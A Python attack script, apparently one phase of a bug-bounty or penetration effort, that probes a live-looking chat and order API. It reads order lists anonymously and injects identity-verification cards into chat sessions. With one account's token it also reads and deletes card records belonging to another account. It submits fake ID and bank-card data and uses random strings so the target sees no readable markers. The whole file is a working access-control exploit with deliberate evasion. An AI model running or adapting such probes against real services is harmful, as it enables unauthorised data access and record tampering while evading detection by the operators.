# -*- coding: utf-8 -*-
"""Phase9 (bbr): stealth-named probes.

1) anonymous /api/order/list?agentAccount=<any>   -> order disclosure check (read-only)
2) kakou-card lifecycle: agent-authenticated card message -> card record -> fake submit
   -> cross-account read with @xk5520 token -> reset cleanup

All target-visible strings are short random base36 (no readable markers).
"""
import json, sys, time
sys.path.insert(0, "../phase4")
import bbr_client as c

T = open("token_p9.txt", encoding="utf-8").read().strip()
OUT = {"steps": []}
S = "pz2026_p9x4k2m7_@xk5520"
S_CUST = "p9x4k2m7"
S_CODE = "kakou_" + S
KF_SID = "pz2026_wbxskft_kftzc"
KF_CODE = "kakou_" + KF_SID
FAKE = {"realName": "q7m", "idCard": "000000000000000000",
        "bankCard": "0000000000000000", "phone": "13800000000"}


def rec(tag, method, path, token=None, body=None, keep=None, redact=()):
    r = c.send(method, path, token=token, json_body=body)
    j = c.jbody(r) if r.get("body") else None
    item = {"tag": tag, "method": method, "path": path, "token": bool(token),
            "status": r.get("status"), "body": j}
    OUT["steps"].append(item)
    s = json.dumps(j, ensure_ascii=False)
    for k in redact:
        s = s.replace(k, "<r>")
    print(f"{tag:24s} {method:6s} {path[:56]:56s} {r.get('status')} {s[:300]}", flush=True)
    time.sleep(1.5)
    return j


# --- 1) anonymous order list disclosure ---
for acct in ("@xk5520", "kftzc"):
    j = rec("order_list_" + acct.strip("@"), "GET",
            "/api/order/list?agentAccount=" + acct.replace("@", "%40"))
    d = (j or {}).get("data")
    if isinstance(d, list):
        item = {"count": len(d),
                "keys": sorted(d[0].keys()) if d and isinstance(d[0], dict) else [],
                "ids_head": [x.get("id") for x in d[:5] if isinstance(x, dict)]}
        OUT["order_list_" + acct] = item
        print("   -> summary:", json.dumps(item, ensure_ascii=False), flush=True)

# --- 2) card creation via authenticated agent send on own synthetic session ---
rec("own_init", "POST", "/api/chat/send", body={
    "sessionId": S, "agentAccount": "@xk5520", "speakerType": 1,
    "customerName": S_CUST, "content": "q7m2x9"})
rec("own_card_send", "POST", "/api/chat/send", token=T, body={
    "sessionId": S, "agentAccount": "@xk5520", "speakerType": 2, "customerName": S_CUST,
    "platform": "pz",
    "content": "[卡片:身份验证:点我去验证:kakou://verify?pageCode=" + S_CODE + "]"})
j = rec("own_check", "GET", "/api/kakou-card/check/" + S_CODE)
own_exists = bool(((j or {}).get("data") or {}).get("exists"))
OUT["own_exists"] = own_exists

if own_exists:
    rec("own_submit", "POST", "/api/kakou-card/submit",
        body=dict(FAKE, code=S_CODE, pageCode=S_CODE))
    rec("own_latest", "GET", "/api/kakou-card/latest/" + S_CODE, token=T)
    rec("own_reset", "DELETE", "/api/kakou-card/reset/" + S_CODE, token=T)
    rec("own_check_after", "GET", "/api/kakou-card/check/" + S_CODE)

# --- 3) cross-account: create card in kftzc-owned session with @xk5520 token ---
rec("kf_card_send", "POST", "/api/chat/send", token=T, body={
    "sessionId": KF_SID, "agentAccount": "kftzc", "speakerType": 2,
    "customerName": "pz2026_wbxskft", "platform": "pz",
    "content": "[卡片:身份验证:点我去验证:kakou://verify?pageCode=" + KF_CODE + "]"})
j = rec("kf_check", "GET", "/api/kakou-card/check/" + KF_CODE)
kf_exists = bool(((j or {}).get("data") or {}).get("exists"))
OUT["kf_exists"] = kf_exists

if kf_exists:
    rec("kf_submit", "POST", "/api/kakou-card/submit",
        body=dict(FAKE, code=KF_CODE, pageCode=KF_CODE))
    rec("kf_latest_cross", "GET", "/api/kakou-card/latest/" + KF_CODE, token=T)
    rec("kf_reset_cross", "DELETE", "/api/kakou-card/reset/" + KF_CODE, token=T)
    rec("kf_check_after", "GET", "/api/kakou-card/check/" + KF_CODE)

json.dump(OUT, open("evidence/p9_probe.json", "w", encoding="utf-8"), ensure_ascii=False, indent=1)
print("saved steps:", len(OUT["steps"]))
